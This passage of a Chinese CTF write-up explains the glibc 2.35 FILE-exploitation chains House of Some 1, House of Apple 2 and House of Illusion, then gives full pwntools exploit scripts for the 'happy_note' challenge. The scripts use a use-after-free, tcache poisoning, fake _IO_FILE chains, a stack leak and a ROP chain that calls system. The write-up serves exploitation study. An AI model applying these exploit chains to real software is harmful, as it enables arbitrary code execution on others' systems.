	      f->_IO_read_end = f->_IO_read_ptr = f->_IO_buf_base;
	      f->_wide_data->_IO_read_end = f->_wide_data->_IO_read_ptr =
		f->_wide_data->_IO_buf_base;
	    }
	}
      f->_wide_data->_IO_write_ptr = f->_wide_data->_IO_read_ptr;
      f->_wide_data->_IO_write_base = f->_wide_data->_IO_write_ptr;
      f->_wide_data->_IO_write_end = f->_wide_data->_IO_buf_end;
      f->_wide_data->_IO_read_base = f->_wide_data->_IO_read_ptr =
	f->_wide_data->_IO_read_end;

      f->_IO_write_ptr = f->_IO_read_ptr;
      f->_IO_write_base = f->_IO_write_ptr;
      f->_IO_write_end = f->_IO_buf_end;
      f->_IO_read_base = f->_IO_read_ptr = f->_IO_read_end;

      f->_flags |= _IO_CURRENTLY_PUTTING;
      if (f->_flags & (_IO_LINE_BUF | _IO_UNBUFFERED))
	f->_wide_data->_IO_write_end = f->_wide_data->_IO_write_ptr;
    }
  if (wch == WEOF)
    return _IO_do_flush (f);
  if (f->_wide_data->_IO_write_ptr == f->_wide_data->_IO_buf_end)
    /* Buffer is really full */
    if (_IO_do_flush (f) == EOF)
      return WEOF;
  *f->_wide_data->_IO_write_ptr++ = wch;
  if ((f->_flags & _IO_UNBUFFERED)
      || ((f->_flags & _IO_LINE_BUF) && wch == L'\n'))
    if (_IO_do_flush (f) == EOF)
      return WEOF;
  return wch;
}
libc_hidden_def (_IO_wfile_overflow)
```

其中调用了`_IO_wdoallocbuf`，在`libio/wgenops.c:364`

```c
void
_IO_wdoallocbuf (FILE *fp)
{
  if (fp->_wide_data->_IO_buf_base)
    return;
  if (!(fp->_flags & _IO_UNBUFFERED))
    if ((wint_t)_IO_WDOALLOCATE (fp) != WEOF)	// <=
      return;
  _IO_wsetb (fp, fp->_wide_data->_shortbuf,
		     fp->_wide_data->_shortbuf + 1, 0);
}
libc_hidden_def (_IO_wdoallocbuf)
```

调用了`_IO_WDOALLOCATE (fp)`

在[笔记vol.4](https://tover.xyz/p/PWN-Note-4-House-of-Some-2/)中学习了`House of Some 2`后，应该知道`vtable`和`_wide_vtable`是独立的，所以这里可以在不影响`vtable`的情况下，让`_IO_WDOALLOCATE`指向任意函数

于是就可以让`_IO_WDOALLOCATE`指向`_IO_new_file_underflow`，这样就可以在`_IO_SYSREAD`指向`_IO_file_read`的情况下调用

```c
read(fp->_fileno, fp->_IO_buf_base, fp->_IO_buf_end - fp->_IO_buf_base)
```

合起来也就是

```c
exit (int status)
> __run_exit_handlers (status, &__exit_funcs, true, true)
==> _IO_cleanup (void)
====> _IO_flush_all_lockp (0)             	// for fp in _IO_list_all:
======> _IO_wfile_overflow (fp, EOF)      	// _IO_OVERFLOW
========> _IO_wdoallocbuf (fp)
==========> _IO_new_file_underflow (fp)		//_IO_WDOALLOCATE
============> read(fp->_fileno, fp->_IO_buf_base, fp->_IO_buf_end - fp->_IO_buf_base)
```

#### House of Illusion

如果看 @CSOME 的[最新Commit（目前是44c61be）](https://github.com/CsomePro/Some-of-House/tree/44c61be9f2782576cbf76ef22f0433bbecea6d0d)，会发现根本不是用`House of Apple 2`链打的，而是用[House of Illusion](https://enllus1on.github.io/2024/01/22/new-read-write-primitive-in-glibc-2-38/#more)

先看看`_IO_file_finish`函数，在`libio/fileops.c:167`

```c
void
_IO_new_file_finish (FILE *fp, int dummy)
{
  if (_IO_file_is_open (fp))
    {
      _IO_do_flush (fp);
      if (!(fp->_flags & _IO_DELETE_DONT_CLOSE))
	_IO_SYSCLOSE (fp);
    }
  _IO_default_finish (fp, 0);
}
libc_hidden_ver (_IO_new_file_finish, _IO_file_finish)
```

调用了`_IO_do_flush`和`_IO_SYSCLOSE`

先看`_IO_do_flush`，在`libio/libioP.h:507`

```c
#define _IO_do_flush(_f) \
  ((_f)->_mode <= 0							      \
   ? _IO_do_write(_f, (_f)->_IO_write_base,				      \
		  (_f)->_IO_write_ptr-(_f)->_IO_write_base)		      \
   : _IO_wdo_write(_f, (_f)->_wide_data->_IO_write_base,		      \
		   ((_f)->_wide_data->_IO_write_ptr			      \
		    - (_f)->_wide_data->_IO_write_base)))
```

也就是

```c
_IO_do_write(_f, (_f)->_IO_write_base, (_f)->_IO_write_ptr-(_f)->_IO_write_base)
```

继续追进`_IO_do_write`，在上面`write`那一节有代码，里面会调用`_IO_SYSWRITE`

如果让`_IO_OVERFLOW`指向`_IO_new_file_finish`的话（比如`&_IO_file_jumps - 0x8`），那么就会调用

```c
_IO_SYSWRITE(fp->_fileno, fp->_IO_write_base, fp->_IO_write_ptr - fp->_IO_write_base)
```

而如果`_IO_OVERFLOW`指向`_IO_new_file_finish`，那么`_IO_SYSWRITE`就是指向`_IO_file_read`，所以实际执行的是

```c
read(fp->_fileno, fp->_IO_write_base, fp->_IO_write_ptr - fp->_IO_write_base)
```

就实现了`read`

最后还需要注意调用了`_IO_SYSCLOSE (fp)`，而这时`_IO_SYSCLOSE`指向的是`_IO_file_seek`，所以影响不大

#### payload

这里最好还是用`House of Illusion`去打，一个是没那么复杂，另一个是它的`payload`会短一点

PS：虽然`House of Apple 2`的构造一下也可以做到一样长，但是也挺麻烦的

给个参考的`payload`模板

```python
def read_template(buf, nbytes, next_fp):
    # read(fp->_fileno, fp->_IO_write_base, fp->_IO_write_ptr - fp->_IO_write_base)
    payload = flat({
        0x10: buf,                                      # _IO_read_end   => in new_do_write,
                                                        #                   bypass fp->_IO_read_end != fp->_IO_write_base
        0x20: buf,                                      # _IO_write_base => read buf
        0x28: buf + nbytes,                             # _IO_write_ptr  => read nbytes
                                                        #                   in _IO_flush_all_lockp,
                                                        #                   fp->_IO_write_ptr > fp->_IO_write_base
        0x68: next_fp,                                  # _chain
        0x70: 0,                                        # _fileno        => read fd, stdin
        0xc0: 0,                                        # _mode          => in _IO_flush_all_lockp,
                                                        #                   fp->_mode <= 0
        0xd8: libc_IO_file_jumps - 0x8,                 # vtable         => _IO_OVERFLOW -> _IO_new_file_finish
                                                        #                => House of Illusion
    }, filler=b"\x00")
    return payload
```

# happy_note（revisit）

最后再用这道题简单地过一下`House of Some 1`的流程

PS：可以结合下面`手动House of Some 1的Exp`一起看

## Part.1 写入fp0

首先在前面已经泄露了`libc_base`，并且可以实现`0x200`字节的任意写

那么按照`House of Some 1`的思路，到这里应该是构造`read`的`fp0`，把`fp0`写到可控地址，然后把`_IO_list_all`改为`fp0`的地址，最后让程序返回或者执行`exit`

先解决`exit`的问题，这个比较简单，在上面 漏洞点 里说了，`delete`里面有个`exit`函数，只要`delete`之前`delete`过的块就可以触发`exit`

再来看`fp0`该怎么写，我的想法是，可以把`_IO_list_all`和`fp0`一起写，后面的`fp1`到`fp5`可以按顺序拼在`fp0`后面，大概是

```
iolist-0x10: 0              0
iolist     : controled_addr 0
iolist+0x10: fp0            ...
... ...    : ...            ...
&fp0+0xe0  : fp1            ...
... ...    : ...            ...
&fp1+0xe0  : fp2            ...
... ...    : ...            ...
```

在这一步要做的是通过`edit`往`iolist`写入`controled_addr`和`fp0`

大概是

```python
controled_addr = libc_iolist + 0x10
fp_addr = [controled_addr + fp_length * i for i in range(6)]

fp0 = read_template(fp_addr[1], fp_length * 2, fp_addr[1]) # todo: read fp1 and fp2
edit(1, p64(0) * 2 + p64(fp_addr[0]) + p64(0) + fp0)
controled_addr += fp_length * 2
delete(3)   # exit
```

## Part.2 泄露栈地址

在执行到`fp0`的`_IO_OVERFLOW`后，就可以触发`read`写入`fp1`和`fp2`

其中`fp1`做的是通过`libc`的`environ`泄露栈地址，执行到`fp1`的`_IO_OVERFLOW`后，可以触发`write`泄露`environ`

这里有一个坑是，如果`exp`执行得比程序快的话（一半情况下都是），`recv` 捕获的就会是程序的历史输出，而不是泄露的栈地址

所以这之前应该加一个`r.recvuntil(b"It's empty!\n")`把历史输出清空掉

合起来大概是

```python
r.recvuntil(b"It's empty!\n")
fp1 = write_template(libc_environ, 8, fp_addr[2])
fp2 = read_template(fp_addr[3], fp_length * 2, fp_addr[3]) # todo: read fp3 and fp4
r.send(fp1 + fp2)
stack_environ = u64(r.recv())
print(f'{hex(stack_environ) = }')
```

## Part.3 确定rop地址

在执行到`fp2`的`_IO_OVERFLOW`后，就可以触发`read`写入`fp3`和`fp4`

其中`fp3`做的是通过`stack_environ`泄露栈上数据，执行到`fp3`的`_IO_OVERFLOW`后，可以触发`write`泄露栈上的数据

但问题是怎么通过泄露出来的数据知道`ret`的地址，也就是`rop`该写在哪个地址

据说 @CSOME 有个很diao的二分法，不过我只会暴力`brute force`，也够用了

首先我在`gdb`上大概可以知道栈长的这样子

```c
00:0000│ rsp 0x7ffc5d62b248 —▸ 0x7f9e76c894ff (_IO_cleanup+15) ◂— mov ebx, eax
01:0008│     0x7ffc5d62b250 —▸ 0x7f9e76dea6e8 (__elf_set___libc_atexit_element__IO_cleanup__) —▸ 0x7f9e76c894f0 (_IO_cleanup) ◂— endbr64
02:0010│     0x7ffc5d62b258 —▸ 0x7f9e76c496f7 (__run_exit_handlers+563) ◂— add rbx, 8
... ...
34:01a0│     0x7ffc5d62b3e8 —▸ 0x7ffc5d62cfd9 ◂— 'LD_LIBRARY_PATH=.'
```

这个例子中，`(_IO_cleanup+15)`那一行，也就是`0x7ffc5d62b248`就是我想要的`ret`地址，而`'LD_LIBRARY_PATH=.'`的那一行，也就是`0x7ffc5d62b3e8`就是`stack_environ`的地址

PS：我用的带符号的调试库得到的数据，如果用题目的库的话可能会没有符号，这时可以通过`pwndbg`的`BACKTRACE`调用栈找到`ret`地址上应该是什么内容，大概是`on_exit`的上两个就是`(_IO_cleanup+15)`

通过例子中的数据可以知道，`ret`地址应该在`stack_environ`上方不远的地方，而且在`libc_base`泄露的情况下，`ret`地址上写的内容也是知道的（也就是例子中的`(_IO_cleanup+15)`）

那么就可以通过`fp3`的`write`泄露`stack_environ`上方的一段数据，然后枚举这段数据中`(_IO_cleanup+15)`的位置，来确定`ret`的地址

大概就是

```python
bf_count = 0x400
assert bf_count % 8 == 0
fp3 = write_template(stack_environ - bf_count, bf_count, fp_addr[4])
fp4 = read_template(fp_addr[5], fp_length, fp_addr[5]) # todo: read fp5
r.send(fp3 + fp4)
stack_data = r.recv()
stack_data = [u64(stack_data[i*8: (i+1)*8]) for i in range(bf_count // 8)]

if DEBUG:
    ret_fun = libc_IO_cleanup = libc.symbols['_IO_cleanup'] + 15
else:
    ret_fun = libc_base + 0x8ebfe   # from gdb

for i in range(len(stack_data)):
    sdi = stack_data[i]
    if sdi == ret_fun:
        rop_addr = stack_environ - bf_count + i * 8
        break
else:
    raise RuntimeError('rop_addr not found')
print(f'{hex(rop_addr) = }')
```

## Part.4 写入rop

在执行到`fp4`的`_IO_OVERFLOW`后，就可以触发`read`写入`fp5`，然后通过`fp5`的`_IO_OVERFLOW`的`read`写入`rop`

`rop`应该就是很熟悉的内容了，而这里需要注意的是`fp5`的`_chain`需要设置为`0`，这样才能结束`_IO_flush_all_lockp`的循环，让函数返回

```python
rop = flat([
    libc_ret,   # align to 16 bytes
    libc_pop_rdi, libc_sh,
    libc_system
], filler=b"\x00")
fp5 = read_template(rop_addr, len(rop), 0) # todo: read rop and return
r.send(fp5)
r.send(rop)
```

# 参考Exp

## 失败例子的Exp（NG）

虽然没打成功，但这里还是象征性地贴一个参考代码：

```python
from pwn import *
from time import sleep
context.log_level = 'debug'
context.arch = 'amd64'
context.terminal = ['wt.exe', 'bash', '-c']
T = 0.1

LOCAL = True
AUTOGDB = True
DEBUG = True
if LOCAL:
    env = {'LD_LIBRARY_PATH': '.'}
    r = process('./happy_note', env=env)
    if AUTOGDB:
        gid, g = gdb.attach(r, api=True, gdbscript='')
        AUTOGDB and g.execute('dir ./src') and sleep(T)
        AUTOGDB and g.execute('c') and sleep(T)
    else:
        gdb.attach(r, gdbscript='dir ./src')
        input('Waiting GDB...')
else:
    AUTOGDB = False
    r = remote('node4.anna.nssctf.cn', 28144)

def add(idx, size, mode=1):
    r.sendlineafter(b'>> ', b'1')
    r.sendlineafter(b'Note size:', str(size).encode())
    r.sendlineafter(b'Choose a note:', str(idx).encode())
    r.sendlineafter(b'Choose a mode: [1] or [2]', str(mode).encode())
    sleep(T)

def delete(idx):
    r.sendlineafter(b'>> ', b'2')
    r.sendlineafter(b'Choose a note:', str(idx).encode())
    sleep(T)

def show(idx):
    r.sendlineafter(b'>> ', b'3')
    r.sendlineafter(b'Which one do you want to show?', str(idx).encode())
    r.recvuntil(b'content: ')
    return r.recvline()[:-1]

def edit(idx, content):
    r.sendlineafter(b'>> ', b'4')
    r.sendlineafter(b'Choose a note:', str(idx).encode())
    r.sendafter(b'Edit your content:', content)
    sleep(T)

def backdoor(idx):
    r.sendlineafter(b'>> ', b'666')
    r.sendlineafter(b'Choose a note:', str(idx).encode())
    sleep(T)

AUTOGDB and g.execute('p "uaf and leak tcache_key"') and sleep(T)
add(0, 0x200)
add(1, 0x200)
AUTOGDB and g.execute('x/12gx $rebase(0x40a0)') and sleep(T)
delete(1)       # make sure tcache->counts[tc_idx] > 0
backdoor(0)     # uaf
AUTOGDB and g.execute('hexdump *(size_t*)$rebase(0x40a0)-0x10 0x240') and sleep(T)
AUTOGDB and g.execute('bins') and sleep(T)
heap_4b0 = u64(show(0).ljust(8, b'\x00'))

edit(0, b'0' * 8)
tcache_key = show(0)[8:]
print(f'{tcache_key.hex() = }')

AUTOGDB and g.execute('p "hijack tcache_perthread_struct"') and sleep(T)
#edit(0, p64(PROTECT_PTR(heap_base + 0x10)))
edit(0, p64(heap_4b0 ^ 0x4b0 ^ 0x10))
AUTOGDB and g.execute('bins') and sleep(T)
add(2, 0x200, 2)    # overlapping chunk 0
add(3, 0x200, 2)    # tcache_perthread_struct
AUTOGDB and g.execute('x/12gx $rebase(0x40a0)') and sleep(T)

AUTOGDB and g.execute('p "leak heap_base"') and sleep(T)
edit(3, '0' * 0x178)
heap_base = u64(show(3)[0x178:].ljust(8, b'\x00')) << 12
AUTOGDB and g.execute('hexdump *(size_t*)$rebase(0x40b8)-0x10 0x200') and sleep(T)
print(f'{hex(heap_base) = }')

def PROTECT_PTR(ptr):
    return (heap_base >> 12) ^ ptr

AUTOGDB and g.execute('p "leak libc_base"') and sleep(T)
# rewrite tcache_perthread_struct
counts = [0] * 64
entries = [0] * 64
tc_idx = (0x210 - 0x20) // 0x10
counts[tc_idx] = 7
entries[tc_idx] = heap_base + 0x2a0     # arbitrary heap address
tps = b''.join([p16(_) for _ in counts] + [p64(_) for _ in entries])[:0x200]
edit(3, tps)
AUTOGDB and g.execute('bins') and sleep(T)

delete(2)
AUTOGDB and g.execute('x/12gx $rebase(0x40a0)') and sleep(T)
AUTOGDB and g.execute('bins') and sleep(T)

if DEBUG:
    libc_base = u64(show(0).ljust(8, b'\x00')) - 0x1e0ce0
    libc = ELF('libc-2.35-debug.so')
else:
    pass
print(f'{hex(libc_base) = }')
libc.address = libc_base

AUTOGDB and g.execute('p "fastbin attack"') and sleep(T)

r.interactive()
r.close()
```

## 自动化House of Some 1的Exp

```python
from pwn import *
from time import sleep
context.log_level = 'debug'
context.arch = 'amd64'
context.terminal = ['wt.exe', 'bash', '-c']
T = 0.1

LOCAL = True
AUTOGDB = True
DEBUG = False
if LOCAL:
    env = {'LD_LIBRARY_PATH': '.'}
    r = process('./happy_note', env=env)
    if AUTOGDB:
        gid, g = gdb.attach(r, api=True, gdbscript='')
        AUTOGDB and g.execute('dir ./src') and sleep(T)
        AUTOGDB and g.execute('c') and sleep(T)
    else:
        gdb.attach(r, gdbscript='dir ./src')
        input('Waiting GDB...')
else:
    AUTOGDB = False
    r = remote('node4.anna.nssctf.cn', 28465)

def add(idx, size, mode=1):
    r.sendlineafter(b'>> ', b'1')
    r.sendlineafter(b'Note size:', str(size).encode())
    r.sendlineafter(b'Choose a note:', str(idx).encode())
    r.sendlineafter(b'Choose a mode: [1] or [2]', str(mode).encode())
    sleep(T)

def delete(idx):
    r.sendlineafter(b'>> ', b'2')
    r.sendlineafter(b'Choose a note:', str(idx).encode())
    sleep(T)

def show(idx):
    r.sendlineafter(b'>> ', b'3')
    r.sendlineafter(b'Which one do you want to show?', str(idx).encode())
    r.recvuntil(b'content: ')
    return r.recvline()[:-1]

def edit(idx, content):
    r.sendlineafter(b'>> ', b'4')
    r.sendlineafter(b'Choose a note:', str(idx).encode())
    r.sendafter(b'Edit your content:', content)
    sleep(T)

def uaf(idx):
    r.sendlineafter(b'>> ', b'666')
    r.sendlineafter(b'Choose a note:', str(idx).encode())
    sleep(T)

AUTOGDB and g.execute('p "fastbin attack and uaf"') and sleep(T)
for i in range(7):
    add(i, 0x78)
add(11, 0x78)
for i in range(7):
    delete(i)
uaf(11)
AUTOGDB and g.execute('bins') and sleep(T)

AUTOGDB and g.execute('p "leak heap_base"') and sleep(T)
heap_base = u64(show(11).ljust(8, b'\x00')) << 12
print(f'{hex(heap_base) = }')

def PROTECT_PTR(ptr, pos):
    #return (heap_base >> 12) ^ ptr
    return (pos >> 12) ^ ptr

AUTOGDB and g.execute('p "leak libc_base"') and sleep(T)
for i in range(8):
    add(i, 0x200)
AUTOGDB and g.execute('x/12gx $rebase(0x40a0)') and sleep(T)
AUTOGDB and g.execute('set $chunk5=*(size_t*)$rebase(0x40c8)-0x10') and sleep(T)
AUTOGDB and g.execute('set $chunk4=*(size_t*)$rebase(0x40c0)-0x10') and sleep(T)
edit(5, b'\x00' * 0x190 + p64(0) + p64(0x81))   # chunk 6 => unsortedbin
                                                # fakechunk => heap_base + 0x1280
edit(4, b'\x00' * 0x190 + p64(0) + p64(0x81))   # todo: rewrite chunk5 => heap_base + 0x1070
delete(7)   # split top_chunk
for i in range(7):
    delete(i)
AUTOGDB and g.execute('hexdump $chunk5 0x500') and sleep(T)

edit(11, p64(PROTECT_PTR(heap_base + 0x1280, heap_base)))
add(10, 0x78)   # chunk10 == chunk11 (pointer)
AUTOGDB and g.execute('bins') and sleep(T)

add(9, 0x78)    # fake_chunk
AUTOGDB and g.execute('x/12gx $rebase(0x40a0)') and sleep(T)
AUTOGDB and g.execute('bins') and sleep(T)

edit(9, b'9' * 0x78)    # calloc => '9' * 0x78 + chunk6->bk
AUTOGDB and g.execute('hexdump $chunk5 0x500') and sleep(T)
if DEBUG:
    libc_base = u64(show(9)[0x78:].ljust(8, b'\x00')) - 0x1e0ce0
    libc = ELF('libc-2.35-debug.so')
else:
    libc_base = u64(show(9)[0x78:].ljust(8, b'\x00')) - 0x1e0ce0 - 0x39000
    # https://libc.blukat.me/d/libc6_2.35-0ubuntu3_amd64.so
    libc = ELF('libc6_2.35-0ubuntu3_amd64.so')
print(f'{hex(libc_base) = }')
libc.address = libc_base

AUTOGDB and g.execute('p "arbitrary write"') and sleep(T)
delete(10)
edit(11, p64(PROTECT_PTR(heap_base + 0x1070, heap_base)))
AUTOGDB and g.execute('bins') and sleep(T)
AUTOGDB and g.execute('x/12gx $rebase(0x40a0)') and sleep(T)
add(10, 0x78)   # chunk10 == chunk11 (pointer)
add(8, 0x78)    # fake_chunk

libc_iolist = libc.symbols['_IO_list_all']
'''
'8' * 0x60
0      size
iolist tcache_key
'''
edit(8, b'8' * 0x60 + p64(0) + p64(0x211) + p64(PROTECT_PTR(libc_iolist - 0x10, heap_base+0x1000)))
AUTOGDB and g.execute('hexdump $chunk4 0x500') and sleep(T)
AUTOGDB and g.execute('bins') and sleep(T)

add(0, 0x200, 2)    # heap_base + 0x10f0
add(1, 0x200, 2)    # _IO_list_all - 0x10 (e->key)
AUTOGDB and g.execute('x/12gx $rebase(0x40a0)') and sleep(T)

AUTOGDB and g.execute('p "house of some 1"') and sleep(T)
from SomeofHouse import HouseOfSome
fake_file_start = libc_iolist + 0x10 + 0xe0 + 0xe8
hos = HouseOfSome(libc=libc, controled_addr=fake_file_start)
payload = hos.hoi_read_file_template(fake_file_start, 0x400, fake_file_start, 0)
print(f'{len(payload) = }')
edit(1, p64(0) * 2 + p64(libc_iolist + 0x10) + p64(0) + payload)

if DEBUG:
    #AUTOGDB and g.execute('p *(struct _IO_FILE_plus *)_IO_list_all') and sleep(T)
    AUTOGDB and g.execute('p *(struct _IO_FILE_plus *)$rebase(0x40a0)') and sleep(T)
    AUTOGDB and g.execute('p &_IO_list_all') and sleep(T)
    AUTOGDB and g.execute('p _IO_list_all') and sleep(T)

#AUTOGDB and g.execute('b *$rebase(0x14f6)') and sleep(T)
#AUTOGDB and g.execute('b _IO_flush_all_lockp') and sleep(T)
#AUTOGDB and g.execute('b _IO_new_file_finish') and sleep(T)
delete(3)   # exit
r.recvuntil(b'empty!\n')
hos.bomb(r)

r.interactive()
r.close()
```

## 手动House of Some 1的Exp

```python
from pwn import *
from time import sleep
context.log_level = 'debug'
context.arch = 'amd64'
context.terminal = ['wt.exe', 'bash', '-c']
T = 0.1

LOCAL = False
AUTOGDB = True
DEBUG = False
if LOCAL:
    env = {'LD_LIBRARY_PATH': '.'}
    r = process('./happy_note', env=env)
    if AUTOGDB:
        gid, g = gdb.attach(r, api=True, gdbscript='')
        sleep(1)
        AUTOGDB and g.execute('dir ./src') and sleep(T)
        AUTOGDB and g.execute('c') and sleep(T)
    else:
        gdb.attach(r, gdbscript='dir ./src')
        input('Waiting GDB...')
else:
    AUTOGDB = False
    r = remote('node4.anna.nssctf.cn', 28208)

def add(idx, size, mode=1):
    r.sendlineafter(b'>> ', b'1')
    r.sendlineafter(b'Note size:', str(size).encode())
    r.sendlineafter(b'Choose a note:', str(idx).encode())
    r.sendlineafter(b'Choose a mode: [1] or [2]', str(mode).encode())
    sleep(T)

def delete(idx):
    r.sendlineafter(b'>> ', b'2')
    r.sendlineafter(b'Choose a note:', str(idx).encode())
    sleep(T)

def show(idx):
    r.sendlineafter(b'>> ', b'3')
    r.sendlineafter(b'Which one do you want to show?', str(idx).encode())
    r.recvuntil(b'content: ')
    return r.recvline()[:-1]

def edit(idx, content):
    r.sendlineafter(b'>> ', b'4')
    r.sendlineafter(b'Choose a note:', str(idx).encode())
    r.sendafter(b'Edit your content:', content)
    sleep(T)

def uaf(idx):
    r.sendlineafter(b'>> ', b'666')
    r.sendlineafter(b'Choose a note:', str(idx).encode())
    sleep(T)

AUTOGDB and g.execute('p "fastbin attack and uaf"') and sleep(T)
for i in range(7):
    add(i, 0x78)
add(11, 0x78)
for i in range(7):
    delete(i)
uaf(11)
AUTOGDB and g.execute('bins') and sleep(T)

AUTOGDB and g.execute('p "leak heap_base"') and sleep(T)
heap_base = u64(show(11).ljust(8, b'\x00')) << 12
print(f'{hex(heap_base) = }')

def PROTECT_PTR(ptr, pos):
    return (pos >> 12) ^ ptr

AUTOGDB and g.execute('p "leak libc_base"') and sleep(T)
for i in range(8):
    add(i, 0x200)
AUTOGDB and g.execute('x/12gx $rebase(0x40a0)') and sleep(T)
AUTOGDB and g.execute('set $chunk5=*(size_t*)$rebase(0x40c8)-0x10') and sleep(T)
AUTOGDB and g.execute('set $chunk4=*(size_t*)$rebase(0x40c0)-0x10') and sleep(T)
edit(5, b'\x00' * 0x190 + p64(0) + p64(0x81))   # chunk 6 => unsortedbin
                                                # fakechunk => heap_base + 0x1280
edit(4, b'\x00' * 0x190 + p64(0) + p64(0x81))   # todo: rewrite chunk5 => heap_base + 0x1070
delete(7)   # split top_chunk
for i in range(7):
    delete(i)
AUTOGDB and g.execute('hexdump $chunk5 0x500') and sleep(T)

edit(11, p64(PROTECT_PTR(heap_base + 0x1280, heap_base)))
add(10, 0x78)   # chunk10 == chunk11 (pointer)
AUTOGDB and g.execute('bins') and sleep(T)

add(9, 0x78)    # fake_chunk
AUTOGDB and g.execute('x/12gx $rebase(0x40a0)') and sleep(T)
AUTOGDB and g.execute('bins') and sleep(T)

edit(9, b'9' * 0x78)    # calloc => '9' * 0x78 + chunk6->bk
AUTOGDB and g.execute('hexdump $chunk5 0x500') and sleep(T)
if DEBUG:
    libc_base = u64(show(9)[0x78:].ljust(8, b'\x00')) - 0x1e0ce0
    libc = ELF('libc-2.35-debug.so')
else:
    libc_base = u64(show(9)[0x78:].ljust(8, b'\x00')) - 0x1e0ce0 - 0x39000
    libc = ELF('libc6_2.35-0ubuntu3_amd64.so')
print(f'{hex(libc_base) = }')
libc.address = libc_base

AUTOGDB and g.execute('p "hijack stdout"') and sleep(T)
delete(10)
edit(11, p64(PROTECT_PTR(heap_base + 0x1070, heap_base)))
AUTOGDB and g.execute('bins') and sleep(T)
AUTOGDB and g.execute('x/12gx $rebase(0x40a0)') and sleep(T)
add(10, 0x78)   # chunk10 == chunk11 (pointer)
add(8, 0x78)    # fake_chunk

libc_iolist = libc.symbols['_IO_list_all']
'''
'8' * 0x60
0      size
stdout tcache_key
'''
edit(8, b'8' * 0x60 + p64(0) + p64(0x211) + p64(PROTECT_PTR(libc_iolist - 0x10, heap_base+0x1000)))
AUTOGDB and g.execute('hexdump $chunk4 0x500') and sleep(T)
AUTOGDB and g.execute('bins') and sleep(T)

add(0, 0x200, 2)
add(1, 0x200, 2)    # _IO_list_all - 0x10 (e->key)
AUTOGDB and g.execute('x/12gx $rebase(0x40a0)') and sleep(T)

AUTOGDB and g.execute('p "house of some 1"') and sleep(T)
libc_IO_file_jumps = libc.symbols['_IO_file_jumps']
libc_environ = libc.symbols['environ']

def read_template(buf, nbytes, next_fp):
    # read(fp->_fileno, fp->_IO_write_base, fp->_IO_write_ptr - fp->_IO_write_base)
    payload = flat({
        0x10: buf,                                      # _IO_read_end   => in new_do_write,
                                                        #                   bypass fp->_IO_read_end != fp->_IO_write_base
        0x20: buf,                                      # _IO_write_base => read buf
        0x28: buf + nbytes,                             # _IO_write_ptr  => read nbytes
                                                        #                   in _IO_flush_all_lockp,
                                                        #                   fp->_IO_write_ptr > fp->_IO_write_base
        0x68: next_fp,                                  # _chain
        0x70: 0,                                        # _fileno        => read fd, stdin
        0xc0: 0,                                        # _mode          => in _IO_flush_all_lockp,
                                                        #                   fp->_mode <= 0
        0xd8: libc_IO_file_jumps - 0x8,                 # vtable         => _IO_OVERFLOW -> _IO_new_file_finish
                                                        #                => House of Illusion
    }, filler=b"\x00")
    return payload

def write_template(buf, nbytes, next_fp):
    # write(fp->_fileno, fp->_IO_write_base, fp->_IO_write_ptr - fp->_IO_write_base)
    payload = flat({
        0x00: 0x800,                                    # _flags         => _IO_CURRENTLY_PUTTING
                                                        #                   in _IO_new_file_overflow,
                                                        #                   bypass (f->_flags & _IO_CURRENTLY_PUTTING) == 0
        0x10: buf,                                      # _IO_read_end   => in new_do_write,
                                                        #                   bypass fp->_IO_read_end != fp->_IO_write_base
        0x20: buf,                                      # _IO_write_base => read buf
        0x28: buf + nbytes,                             # _IO_write_ptr  => read nbytes
                                                        #                   in _IO_flush_all_lockp,
                                                        #                   fp->_IO_write_ptr > fp->_IO_write_base
        0x68: next_fp,                                  # _chain
        0x70: 1,                                        # _fileno        => read fd, stdin
        0xc0: 0,                                        # _mode          => in _IO_flush_all_lockp,
                                                        #                   fp->_mode <= 0
        0xd8: libc_IO_file_jumps,                       # vtable         => _IO_OVERFLOW -> _IO_new_file_overflow
    }, filler=b"\x00")
    return payload

read_length = len(read_template(0, 0, 0))
write_length = len(write_template(0, 0, 0))
assert read_length == write_length
fp_length = read_length

controled_addr = libc_iolist + 0x10
fp_addr = [controled_addr + fp_length * i for i in range(6)]

if DEBUG:
    #AUTOGDB and g.execute('b _IO_flush_all_lockp') and sleep(T)
    #AUTOGDB and g.execute('b genops.c:701') and sleep(T)
    AUTOGDB and g.execute('b _IO_new_file_finish') and sleep(T)

'''
iolist-0x10: 0              0
iolist     : controled_addr 0
iolist+0x10: fp0            ...
'''
fp0 = read_template(fp_addr[1], fp_length * 2, fp_addr[1]) # todo: read fp1 and fp2
edit(1, p64(0) * 2 + p64(fp_addr[0]) + p64(0) + fp0)
controled_addr += fp_length * 2
delete(3)   # exit

if DEBUG:
    AUTOGDB and g.execute('b _IO_new_file_overflow') and sleep(T)

r.recvuntil(b"It's empty!\n")
fp1 = write_template(libc_environ, 8, fp_addr[2])
fp2 = read_template(fp_addr[3], fp_length * 2, fp_addr[3]) # todo: read fp3 and fp4
r.send(fp1 + fp2)
stack_environ = u64(r.recv())
print(f'{hex(stack_environ) = }')

'''
00:0000│ rsp 0x7ffc5d62b248 —▸ 0x7f9e76c894ff (_IO_cleanup+15) ◂— mov ebx, eax
01:0008│     0x7ffc5d62b250 —▸ 0x7f9e76dea6e8 (__elf_set___libc_atexit_element__IO_cleanup__) —▸ 0x7f9e76c894f0 (_IO_cleanup) ◂— endbr64
02:0010│     0x7ffc5d62b258 —▸ 0x7f9e76c496f7 (__run_exit_handlers+563) ◂— add rbx, 8
... ...
34:01a0│     0x7ffc5d62b3e8 —▸ 0x7ffc5d62cfd9 ◂— 'LD_LIBRARY_PATH=.'
'''

# find ret address of _IO_flush_all_lockp to flush_cleanup (brute force)
bf_count = 0x400
assert bf_count % 8 == 0
fp3 = write_template(stack_environ - bf_count, bf_count, fp_addr[4])
fp4 = read_template(fp_addr[5], fp_length, fp_addr[5]) # todo: read fp5
r.send(fp3 + fp4)
stack_data = r.recv()
stack_data = [u64(stack_data[i*8: (i+1)*8]) for i in range(bf_count // 8)]

if DEBUG:
    ret_fun = libc_IO_cleanup = libc.symbols['_IO_cleanup'] + 15
else:
    ret_fun = libc_base + 0x8ebfe	# from gdb

for i in range(len(stack_data)):
    sdi = stack_data[i]
    if sdi == ret_fun:
        rop_addr = stack_environ - bf_count + i * 8
        break
else:
    raise RuntimeError('rop_addr not found')
print(f'{hex(rop_addr) = }')

if DEBUG:
    libc_ret = libc_base + 0x2c704
    libc_pop_rdi = libc_base + 0x2c7f9
else:
    libc_pop_rdi = libc_base + 0x2a3e5
    libc_ret = libc_base + 0x29cd6
libc_system = libc.symbols['system']
